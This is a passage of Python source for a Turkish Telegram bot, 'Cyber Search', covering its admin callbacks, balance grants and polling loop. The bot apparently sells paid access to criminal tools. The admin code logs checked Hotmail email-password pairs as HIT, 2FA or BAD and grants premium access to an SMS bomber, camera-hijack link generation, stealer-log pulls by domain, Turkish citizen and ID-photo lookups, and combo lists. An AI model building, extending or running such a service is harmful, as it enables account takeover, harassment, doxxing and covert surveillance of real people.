                txt = "🚫 <b>YASAKLI KULLANICILAR</b>\n"
                for u_id, uname, fname, reason in banned:
                    txt += f"👤 @{uname or fname or u_id}\n📌 Sebep: {reason}\n"
                bot_instance.send_message(cid, txt[:4096])
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            return
        elif action == "announce":
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            USER_STATES[uid] = {"action": "adm_announce"}
            bot_instance.send_message(cid, "📢 Duyuru mesajını yaz ve gönder:")
            return
        elif action == "listbots":
            registry = _load_registry()
            if not registry: bot_instance.send_message(cid, s(uid, "multi_bot_no_bots"))
            else:
                lines = [s(uid, "multi_bot_list"), "─" * 30, ""]
                for token, info in registry.items():
                    with _PROC_LOCK:
                        proc = _CHILD_PROCS.get(token)
                        status = s(uid, "multi_bot_running") if proc and proc.poll() is None else s(uid, "multi_bot_stopped")
                    lines.append(f"🔑 `{token}`")
                    lines.append(f"   📌 {status}  📋 PID: {info.get('pid','—')}")
                    lines.append(f"   👤 Sahip: {info.get('owner_id','—')}  📅 {info.get('added','—')[:16]}")
                    lines.append("")
                lines.append("─" * 30)
                lines.append(s(uid, "multi_bot_total", count=len(registry)))
                bot_instance.send_message(cid, "\n".join(lines))
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            return
        elif action == "hotmail_log":
            logs = get_hotmail_logs(30)
            if not logs: bot_instance.send_message(cid, "📭 Hotmail log kaydı bulunamadı.")
            else:
                txt = "📋 <b>HOTMAIL LOG</b>\n"
                for u_id, uname, email, password, status, detail, date in logs:
                    emoji = "✅" if status == "HIT" else "🔐" if status == "2FA" else "❌" if status == "BAD" else "⚠️"
                    txt += f"{emoji} @{uname or u_id} | {email} | {status}"
                    if detail: txt += f" ({detail})"
                    txt += f" | {date[:16]}\n"
                bot_instance.send_message(cid, txt[:4096])
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            return
        
        
        
        elif action == "mobius_give":
            try:
                bot_instance.answer_callback_query(call.id)
            except Exception:
                pass
            USER_STATES[uid] = {"action": "adm_mobius_give"}
            bot_instance.send_message(cid, "🔍 TG-OSINT Bakiye Ver\n<code>USER_ID MIKTAR</code>", parse_mode="HTML")
            return
        elif action == "mobius_take":
            try:
                bot_instance.answer_callback_query(call.id)
            except Exception:
                pass
            USER_STATES[uid] = {"action": "adm_mobius_take"}
            bot_instance.send_message(cid, "➖ TG-OSINT Bakiye Al\n<code>USER_ID MIKTAR</code>", parse_mode="HTML")
            return

        elif action == "vesika_give":
            try:
                bot_instance.answer_callback_query(call.id)
            except Exception:
                pass
            USER_STATES[uid] = {"action": "adm_vesika_give"}
            bot_instance.send_message(cid, "🪪 Vesika Bakiye Ver\n<code>USER_ID MIKTAR</code>", parse_mode="HTML")
            return
        elif action == "vesika_take":
            try:
                bot_instance.answer_callback_query(call.id)
            except Exception:
                pass
            USER_STATES[uid] = {"action": "adm_vesika_take"}
            bot_instance.send_message(cid, "➖ Vesika Bakiye Al\n<code>USER_ID MIKTAR</code>", parse_mode="HTML")
            return
        elif action == "turkey_give":
            try:
                bot_instance.answer_callback_query(call.id)
            except Exception:
                pass
            USER_STATES[uid] = {"action": "adm_turkey_give"}
            bot_instance.send_message(cid, "🇹🇷 TR Sorgu Hak Ver\n<code>USER_ID MIKTAR</code>", parse_mode="HTML")
            return
        elif action == "turkey_take":
            try:
                bot_instance.answer_callback_query(call.id)
            except Exception:
                pass
            USER_STATES[uid] = {"action": "adm_turkey_take"}
            bot_instance.send_message(cid, "➖ TR Sorgu Hak Al\n<code>USER_ID MIKTAR</code>", parse_mode="HTML")
            return

        elif action == "combo_give":
            try:
                bot_instance.answer_callback_query(call.id)
            except Exception:
                pass
            USER_STATES[uid] = {"action": "adm_combo_give"}
            bot_instance.send_message(cid, "📦 Combo Bakiye Ver\n<code>USER_ID MIKTAR</code>", parse_mode="HTML")
            return
        elif action == "combo_take":
            try:
                bot_instance.answer_callback_query(call.id)
            except Exception:
                pass
            USER_STATES[uid] = {"action": "adm_combo_take"}
            bot_instance.send_message(cid, "➖ Combo Bakiye Al\n<code>USER_ID MIKTAR</code>", parse_mode="HTML")
            return

        elif action == "tgid_give":
            m = bot_instance.send_message(cid, "🆔 <b>TG-ID Bakiye Ver</b>\nFormat: <code>USER_ID MIKTAR</code>\nÖrnek: <code>123456789 50</code>")
            register_step(bot_instance, m, lambda m: _admin_tgid_give(m, bot_instance))
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            return
        elif action == "tgid_take":
            m = bot_instance.send_message(cid, "➖ <b>TG-ID Bakiye Al</b>\nFormat: <code>USER_ID MIKTAR</code>\nÖrnek: <code>123456789 10</code>")
            register_step(bot_instance, m, lambda m: _admin_tgid_take(m, bot_instance))
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            return
        elif action == "tgid_logs":
            conn = sqlite3.connect(DB_PATH); c = conn.cursor()
            c.execute("SELECT user_id, username, target, status, date FROM tgid_logs ORDER BY id DESC LIMIT 20")
            logs = c.fetchall(); conn.close()
            if not logs: bot_instance.send_message(cid, "📭 TG-ID sorgu logu yok.")
            else:
                txt = "📋 <b>SON 20 TG-ID SORGU</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                for u_id, uname, target, status, date in logs:
                    ico = "✅" if status == "OK" else "❌"
                    txt += f"{ico} @{target} — @{uname or u_id} | {date[5:16]}\n"
                bot_instance.send_message(cid, txt[:4096])
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            return
        elif action == "tgid_purchases":
            conn = sqlite3.connect(DB_PATH); c = conn.cursor()
            c.execute("SELECT user_id, username, package, queries, stars, date FROM tgid_purchases ORDER BY id DESC LIMIT 20")
            logs = c.fetchall(); conn.close()
            if not logs: bot_instance.send_message(cid, "📭 TG-ID satın alma yok.")
            else:
                txt = "💰 <b>SON 20 TG-ID SATIN ALMA</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                for u_id, uname, package, q, stars, date in logs:
                    txt += f"👤 @{uname or u_id} | {package} | +{q} | {stars}⭐ | {date[5:16]}\n"
                bot_instance.send_message(cid, txt[:4096])
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            return
    except Exception as e:
        print(f"[ADMIN CALLBACK ERROR] {e}")
        try: bot_instance.answer_callback_query(call.id, "⚠️ Bir hata oluştu!", show_alert=True)
        except: pass

def _admin_remove(msg, bot_instance):
    tid, tuname = _resolve_target(msg.text.strip())
    if not tid: bot_instance.reply_to(msg, "❌ Kullanıcı bulunamadı!"); return
    removed = []
    if is_premium(tid): remove_premium(tid); removed.append("Hotmail")
    if is_premium_osint(tid): remove_premium_osint(tid); removed.append("OSINT")
    if is_premium_log(tid): remove_premium_log(tid); removed.append("LOG")
    if is_premium_lmnx(tid): remove_premium_lmnx(tid); removed.append("LMNX")
    if removed: bot_instance.reply_to(msg, f"✅ @{tuname or tid} {', '.join(removed)} Premium kaldırıldı!")
    else: bot_instance.reply_to(msg, f"ℹ️ @{tuname or tid} zaten Premium değil!")

def _admin_sms_give_user(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID:
        return
    tid, tuname = _resolve_target((msg.text or "").strip())
    if not tid:
        bot_instance.reply_to(msg, "❌ Kullanıcı bulunamadı! ID veya @username gir.")
        return
    add_user(tid, tuname or "", "")
    if set_premium_sms(tid, tuname or str(tid), days=None, package_label="Admin SMS Sinirsiz"):
        left = sms_access_left(tid)
        bot_instance.reply_to(
            msg,
            f"✅ <b>SMS Bomber Premium verildi!</b>\n"
            f"📦 Paket: <b>Sınırsız</b>\n"
            f"⏱ Süre: <b>{left}</b>\n"
            f"👤 @{tuname or tid}\n"
            f"🆔 <code>{tid}</code>",
            parse_mode="HTML"
        )
        try:
            bot_instance.send_message(
                tid,
                "🎁 <b>Admin sana SMS Bomber Premium verdi!</b>\n"
                "💣 Sınırsız kullanım aktif.\n"
                "Araçlar → SMS Bomber",
                parse_mode="HTML"
            )
        except Exception:
            pass
    else:
        bot_instance.reply_to(msg, "❌ SMS Premium verilemedi.")


def _admin_log_give_user(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID: return
    tid, tuname = _resolve_target(msg.text.strip())
    if not tid:
        bot_instance.reply_to(msg, "❌ Kullanıcı bulunamadı! @kullanici veya ID gir."); return
    add_user(tid, tuname or "", "")
    if is_premium_log(tid):
        bot_instance.reply_to(msg, f"ℹ️ @{tuname or tid} zaten LOG Premium!"); return
    if set_premium_log(tid, tuname or str(tid)):
        bot_instance.reply_to(msg, f"✅ <b>LOG Premium verildi!</b>\n👤 @{tuname or tid}\n🆔 <code>{tid}</code>")
        try:
            bot_instance.send_message(tid, "🎁 <b>Admin sana LOG Premium verdi!</b>\n📂 Sınırsız domain log çekme aktif.\n📅 Veriler: 2025 & 2026")
        except:
            pass
    else:
        bot_instance.reply_to(msg, "❌ LOG Premium verilemedi.")

def _admin_camera_give_user(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID: return
    tid, tuname = _resolve_target(msg.text.strip())
    if not tid:
        bot_instance.reply_to(msg, "❌ Kullanıcı bulunamadı! @kullanici veya ID gir."); return
    add_user(tid, tuname or "", "")
    if is_premium_camera(tid):
        bot_instance.reply_to(msg, f"ℹ️ @{tuname or tid} zaten Kamera Üyeliği var!"); return
    if set_premium_camera(tid, tuname or str(tid)):
        bot_instance.reply_to(msg, f"✅ <b>Kamera Üyeliği verildi!</b>\n👤 @{tuname or tid}\n🆔 <code>{tid}</code>")
        try:
            bot_instance.send_message(
                tid,
                "🎁 <b>Admin sana Kamera Sızma Üyeliği verdi!</b>\n"
                "📷 Artık sınırsız kamera linki oluşturabilirsin.\n"
                "Araçlar → Kamera Sızma 📷"
            )
        except:
            pass
    else:
        bot_instance.reply_to(msg, "❌ Kamera Üyeliği verilemedi.")

def _admin_aiimg_give(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID: return
    try:
        parts = msg.text.strip().split()
        target = int(parts[0])
        amount = int(parts[1])
        if amount <= 0:
            raise ValueError
    except:
        bot_instance.reply_to(msg, "❌ Geçersiz format! Örnek: <code>123456789 20</code>"); return
    add_user(target, "", "")
    aiimg_init_user(target)
    aiimg_add_balance(target, amount)
    new_bal = aiimg_get_balance(target)
    bot_instance.reply_to(
        msg,
        f"✅ <b>AI Image Bakiye Verildi!</b>\n"
        f"🆔 Kullanıcı: <code>{target}</code>\n"
        f"➕ Miktar: <b>+{amount}</b> hak\n"
        f"💰 Yeni bakiye: <b>{new_bal}</b>"
    )
    try:
        bot_instance.send_message(
            target,
            f"🎁 <b>Admin sana AI Image hakkı verdi!</b>\n"
            f"➕ Eklenen: <b>+{amount}</b> üretim hakkı\n"
            f"💰 Yeni bakiyen: <b>{new_bal}</b>"
        )
    except:
        pass

def _admin_aiimg_take(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID: return
    try:
        parts = msg.text.strip().split()
        target = int(parts[0])
        amount = int(parts[1])
        if amount <= 0:
            raise ValueError
    except:
        bot_instance.reply_to(msg, "❌ Geçersiz format! Örnek: <code>123456789 5</code>"); return
    current = aiimg_get_balance(target)
    new_bal = max(0, current - amount)
    aiimg_set(target, "balance", new_bal)
    bot_instance.reply_to(
        msg,
        f"✅ <b>AI Image Bakiye Alındı!</b>\n"
        f"🆔 Kullanıcı: <code>{target}</code>\n"
        f"➖ Miktar: <b>-{amount}</b>\n"
        f"💰 Yeni bakiye: <b>{new_bal}</b>"
    )

def _admin_ban(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID:
        return
    tid, tuname = _resolve_target((msg.text or "").strip())
    if not tid:
        bot_instance.reply_to(msg, "❌ Kullanıcı bulunamadı! ID gir: <code>123456789</code>", parse_mode="HTML")
        return
    USER_STATES[msg.from_user.id] = {"action": "adm_ban_reason", "tid": tid, "tuname": tuname or str(tid)}
    bot_instance.reply_to(
        msg,
        f"🚫 Hedef: <code>{tid}</code> @{tuname or '—'}\nBan sebebini yaz:",
        parse_mode="HTML"
    )

def _admin_ban_reason(msg, bot_instance, tid, tuname):
    if msg.from_user.id != ADMIN_ID:
        return
    reason = (msg.text or "").strip() or "Kural ihlali"
    ban_user(tid, reason)
    if is_banned(tid):
        bot_instance.reply_to(
            msg,
            f"✅ <b>Banlandı</b>\n👤 @{tuname or tid}\n🆔 <code>{tid}</code>\n📌 Sebep: {reason}",
            parse_mode="HTML"
        )
        try:
            bot_instance.send_message(
                tid,
                f"🚫 <b>YASAKLANDINIZ!</b>\n📌 Sebep: {reason}\n📞 İtiraz: @dijitaliz",
                parse_mode="HTML"
            )
        except Exception:
            pass
    else:
        bot_instance.reply_to(msg, "❌ Ban yazılamadı.")

def _admin_unban(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID:
        return
    tid, tuname = _resolve_target((msg.text or "").strip())
    if not tid:
        bot_instance.reply_to(msg, "❌ Kullanıcı bulunamadı!"); return
    unban_user(tid)
    if not is_banned(tid):
        bot_instance.reply_to(
            msg,
            f"✅ <b>Ban kaldırıldı</b>\n👤 @{tuname or tid}\n🆔 <code>{tid}</code>",
            parse_mode="HTML"
        )
        try:
            bot_instance.send_message(tid, "✅ Banın kaldırıldı. Botu tekrar kullanabilirsin.")
        except Exception:
            pass
    else:
        bot_instance.reply_to(msg, "❌ Ban kaldırılamadı.")

def _admin_announce(msg, bot_instance):
    announcement = msg.text.strip()
    if not announcement:
        bot_instance.reply_to(msg, "❌ Kullanım: /duyuru MESAJ"); return
    users = get_all_users()
    if not users:
        bot_instance.reply_to(msg, "❌ Gönderilecek kullanıcı bulunamadı."); return
    sent = 0; failed = 0
    for user_id, username, first_name, banned in users:
        if banned: continue
        try:
            txt = f"📢 **DUYURU**\n{announcement}\n📅 {datetime.now().strftime('%d.%m.%Y %H:%M')}"
            bot_instance.send_message(user_id, txt); sent += 1; time.sleep(0.1)
        except: failed += 1
    bot_instance.reply_to(msg, f"✅ Duyuru gönderildi!\n✅ Başarılı: {sent}\n❌ Başarısız: {failed}\n👥 Toplam: {sent + failed}")




def _admin_turkey_give(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID:
        return
    try:
        parts = msg.text.strip().split()
        target = int(parts[0])
        amount = int(parts[1])
        if amount <= 0:
            raise ValueError
    except Exception:
        bot_instance.reply_to(msg, "❌ <code>USER_ID MIKTAR</code>", parse_mode="HTML")
        return
    add_user(target, "", "")
    turkey_init_user(target)
    turkey_add_balance(target, amount)
    bal = turkey_get_balance(target)
    bot_instance.reply_to(
        msg,
        f"✅ +{amount} TR sorgu hakkı: <code>{target}</code>\n💰 Bakiye: <b>{bal}</b>\n{turkey_status_text(target)}",
        parse_mode="HTML",
    )
    try:
        bot_instance.send_message(
            target,
            f"🎁 Admin sana <b>+{amount}</b> Türkiye sorgu hakkı verdi!\n💰 Bakiye: <b>{bal}</b>",
            parse_mode="HTML",
        )
    except Exception:
        pass

def _admin_turkey_take(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID:
        return
    try:
        parts = msg.text.strip().split()
        target = int(parts[0])
        amount = int(parts[1])
        if amount <= 0:
            raise ValueError
    except Exception:
        bot_instance.reply_to(msg, "❌ <code>USER_ID MIKTAR</code>", parse_mode="HTML")
        return
    current = turkey_get_balance(target)
    new_bal = max(0, current - amount)
    turkey_set(target, "query_balance", new_bal)
    bot_instance.reply_to(
        msg,
        f"✅ -{amount} TR sorgu: <code>{target}</code>\n💰 Yeni: <b>{new_bal}</b>",
        parse_mode="HTML",
    )

def _admin_vesika_give(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID:
        return
    try:
        parts = msg.text.strip().split()
        target = int(parts[0])
        amount = int(parts[1])
        if amount <= 0:
            raise ValueError
    except Exception:
        bot_instance.reply_to(msg, "❌ <code>USER_ID MIKTAR</code>", parse_mode="HTML")
        return
    add_user(target, "", "")
    vesika_init_user(target)
    vesika_add_balance(target, amount)
    bal = vesika_get_balance(target)
    bot_instance.reply_to(
        msg,
        f"✅ +{amount} Vesika hakkı: <code>{target}</code>\n💰 Bakiye: <b>{bal}</b>",
        parse_mode="HTML",
    )
    try:
        bot_instance.send_message(
            target,
            f"🎁 Admin sana <b>+{amount}</b> Vesika hakkı verdi!\n💰 Bakiye: <b>{bal}</b>",
            parse_mode="HTML",
        )
    except Exception:
        pass

def _admin_vesika_take(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID:
        return
    try:
        parts = msg.text.strip().split()
        target = int(parts[0])
        amount = int(parts[1])
        if amount <= 0:
            raise ValueError
    except Exception:
        bot_instance.reply_to(msg, "❌ <code>USER_ID MIKTAR</code>", parse_mode="HTML")
        return
    current = vesika_get_balance(target)
    new_bal = max(0, current - amount)
    vesika_set_balance(target, new_bal)
    bot_instance.reply_to(
        msg,
        f"✅ -{amount} Vesika: <code>{target}</code>\n💰 Yeni: <b>{new_bal}</b>",
        parse_mode="HTML",
    )

def _admin_combo_give(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID:
        return
    try:
        parts = msg.text.strip().split()
        target = int(parts[0]); amount = int(parts[1])
        if amount <= 0:
            raise ValueError
    except Exception:
        bot_instance.reply_to(msg, "❌ <code>USER_ID MIKTAR</code>", parse_mode="HTML")
        return
    add_user(target, "", "")
    combo_init_user(target)
    combo_add_balance(target, amount)
    bot_instance.reply_to(
        msg,
        f"✅ +{amount} Combo hakkı: <code>{target}</code>\n💰 Bakiye: <b>{combo_get_balance(target)}</b>",
        parse_mode="HTML",
    )
    try:
        bot_instance.send_message(
            target,
            f"🎁 Admin sana <b>+{amount}</b> Combo hakkı verdi!\n💰 Bakiye: <b>{combo_get_balance(target)}</b>",
            parse_mode="HTML",
        )
    except Exception:
        pass

def _admin_combo_take(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID:
        return
    try:
        parts = msg.text.strip().split()
        target = int(parts[0]); amount = int(parts[1])
        if amount <= 0:
            raise ValueError
    except Exception:
        bot_instance.reply_to(msg, "❌ <code>USER_ID MIKTAR</code>", parse_mode="HTML")
        return
    current = combo_get_balance(target)
    new_bal = max(0, current - amount)
    combo_set(target, "query_balance", new_bal)
    bot_instance.reply_to(
        msg,
        f"✅ -{amount} Combo: <code>{target}</code>\n💰 Yeni: <b>{new_bal}</b>",
        parse_mode="HTML",
    )

def _admin_tgid_give(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID: return
    try:
        parts = msg.text.strip().split(); target = int(parts[0]); amount = int(parts[1])
        if amount <= 0: raise ValueError
    except:
        bot_instance.reply_to(msg, "❌ Geçersiz format! Örnek: <code>123456789 50</code>"); return
    add_user(target, "", ""); tgid_init_user(target); tgid_add_balance(target, amount)
    bot_instance.reply_to(msg, f"✅ <b>TG-ID Bakiye Verildi!</b>\n🆔 Kullanıcı: <code>{target}</code>\n➕ Miktar: <b>+{amount}</b>\n💰 Yeni bakiye: <b>{tgid_get_balance(target)}</b>")
    try: bot_instance.send_message(target, f"🎁 <b>Admin sana Telegram ID Sorgu bakiyesi verdi!</b>\n➕ Eklenen: <b>+{amount}</b> sorgu\n💰 Yeni bakiyen: <b>{tgid_get_balance(target)}</b>")
    except: pass

def _admin_tgid_take(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID: return
    try:
        parts = msg.text.strip().split(); target = int(parts[0]); amount = int(parts[1])
        if amount <= 0: raise ValueError
    except:
        bot_instance.reply_to(msg, "❌ Geçersiz format! Örnek: <code>123456789 10</code>"); return
    current = tgid_get_balance(target); new_bal = max(0, current - amount)
    tgid_set(target, "query_balance", new_bal)
    bot_instance.reply_to(msg, f"✅ <b>TG-ID Bakiye Alındı!</b>\n🆔 Kullanıcı: <code>{target}</code>\n➖ Miktar: <b>-{amount}</b>\n💰 Yeni bakiye: <b>{new_bal}</b>")


def _admin_accid_give(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID: return
    try:
        parts = msg.text.strip().split(); target = int(parts[0]); amount = int(parts[1])
        if amount <= 0: raise ValueError
    except: bot_instance.reply_to(msg, "❌ <code>USER_ID MIKTAR</code>", parse_mode="HTML"); return
    add_user(target, "", ""); accid_init_user(target); accid_add_balance(target, amount)
    bot_instance.reply_to(msg, f"✅ +{amount} ACCID hakkı: <code>{target}</code>\n💰 Bakiye: <b>{accid_get_balance(target)}</b>", parse_mode="HTML")
    try: bot_instance.send_message(target, f"🎁 Admin +{amount} Account ID hakkı verdi!")
    except: pass

def _admin_accid_take(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID: return
    try:
        parts = msg.text.strip().split(); target = int(parts[0]); amount = int(parts[1])
        if amount <= 0: raise ValueError
    except: bot_instance.reply_to(msg, "❌ <code>USER_ID MIKTAR</code>", parse_mode="HTML"); return
    current = accid_get_balance(target); new_bal = max(0, current - amount)
    accid_set(target, "query_balance", new_bal)
    bot_instance.reply_to(msg, f"✅ -{amount} ACCID: <code>{target}</code>\n💰 Yeni: <b>{new_bal}</b>", parse_mode="HTML")

# ══════════════════════════════════════════════════════════════
#  MAIN
# ══════════════════════════════════════════════════════════════

def _force_delete_webhook(token, label="BOT"):
    """409 Conflict cozumu: webhook'u HTTP ile zorla sil, sonucu logla."""
    token = (token or "").strip()
    if not token:
        return False
    base = f"https://api.telegram.org/bot{token}"
    ok = False
    try:
        # 1) Mevcut webhook bilgisini goster
        try:
            info = requests.get(f"{base}/getWebhookInfo", timeout=15).json()
            wh = (info.get("result") or {})
            url = wh.get("url") or ""
            print(f"[{label}] getWebhookInfo url={url!r} pending={wh.get('pending_update_count')}")
        except Exception as e:
            print(f"[{label}] getWebhookInfo hata: {e}")

        # 2) deleteWebhook (birkaç deneme)
        for attempt in range(1, 4):
            try:
                r = requests.get(
                    f"{base}/deleteWebhook",
                    params={"drop_pending_updates": "true"},
                    timeout=20,
                )
                data = r.json() if r.content else {}
                print(f"[{label}] deleteWebhook try#{attempt}: HTTP {r.status_code} -> {data}")
                if data.get("ok"):
                    ok = True
                    break
            except Exception as e:
                print(f"[{label}] deleteWebhook try#{attempt} hata: {e}")
            time.sleep(1)

        # 3) telebot uzerinden de dene
        try:
            b = telebot.TeleBot(token)
            b.delete_webhook(drop_pending_updates=True)
            print(f"[{label}] telebot.delete_webhook OK")
            ok = True
        except Exception as e:
            print(f"[{label}] telebot.delete_webhook: {e}")

        # 4) Dogrula
        try:
            info2 = requests.get(f"{base}/getWebhookInfo", timeout=15).json()
            url2 = ((info2.get("result") or {}).get("url")) or ""
            print(f"[{label}] webhook son durum url={url2!r}")
            if url2:
                print(f"[{label}] UYARI: Webhook hala dolu! Baska bir servis set ediyor olabilir.")
            else:
                ok = True
        except Exception as e:
            print(f"[{label}] dogrulama hata: {e}")
    except Exception as e:
        print(f"[{label}] _force_delete_webhook fatal: {e}")
    return ok


if __name__ == "__main__":
    child_mode = False
    child_token = None
    argv = sys.argv[1:]
    for i, arg in enumerate(argv):
        if arg == "--bot" and i + 1 < len(argv):
            child_mode = True
            child_token = argv[i + 1]

    if child_mode and child_token:
        print(f"[CHILD] Starting bot with token: {child_token[:10]}...")
        _force_delete_webhook(child_token, "CHILD")
        child_bot = telebot.TeleBot(child_token, parse_mode="HTML", threaded=True)
        _patch_bot_emoji(child_bot)
        register_handlers(child_bot)
        print(f"[CHILD] Bot {child_token[:10]}... ready!")
        while True:
            try:
                _force_delete_webhook(child_token, "CHILD")
                child_bot.infinity_polling(
                    timeout=60,
                    long_polling_timeout=50,
                    none_stop=True,
                    interval=0,
                    allowed_updates=[
                        "message", "callback_query", "pre_checkout_query",
                        "successful_payment", "edited_message",
                    ],
                )
            except Exception as e:
                print(f"[CHILD] Polling error: {e}")
                time.sleep(3)
        sys.exit(0)

    # ── ANA BOT ──
    print("[MAIN] Webhook temizleniyor (409 fix)...")
    _force_delete_webhook(BOT_TOKEN, "MAIN")
    time.sleep(1)

    main_bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML", threaded=True)
    _patch_bot_emoji(main_bot)
    register_handlers(main_bot)

    # Kayitli child botlari baslat (ayri process; ayni token'i atlar)
    print("[MAIN] Starting saved bots...")
    try:
        start_saved_bots()
    except Exception as e:
        print(f"[MAIN] start_saved_bots: {e}")

    print("""
╔══════════════════════════════════════════════════════╗
║       🕵🏻 Cyber Search — PRODUCTION                   ║
║         Developer: @dijitaliz                        ║
╠══════════════════════════════════════════════════════╣
║  ✅ Webhook force-delete (409 fix)                   ║
║  ✅ Telegram ID Sorgu (Sherlock)                     ║
║  ✅ Hotmail · SMS · AI · LOG · EXIF                  ║
╚══════════════════════════════════════════════════════╝
""")

    while True:
        try:
            print("[MAIN] Polling basliyor...")
            _force_delete_webhook(BOT_TOKEN, "MAIN")
            time.sleep(0.5)
            main_bot.infinity_polling(
                timeout=60,
                long_polling_timeout=50,
                none_stop=True,
                interval=0,
                allowed_updates=[
                    "message", "callback_query", "pre_checkout_query",
                    "successful_payment", "edited_message",
                ],
            )
        except Exception as e:
            err = str(e)
            print(f"[HATA] {err}")
            if "409" in err or "Conflict" in err or "webhook" in err.lower():
                print("[MAIN] 409 algilandi — webhook tekrar siliniyor, 5sn bekleniyor...")
                _force_delete_webhook(BOT_TOKEN, "MAIN")
                time.sleep(5)
            else:
                time.sleep(5)
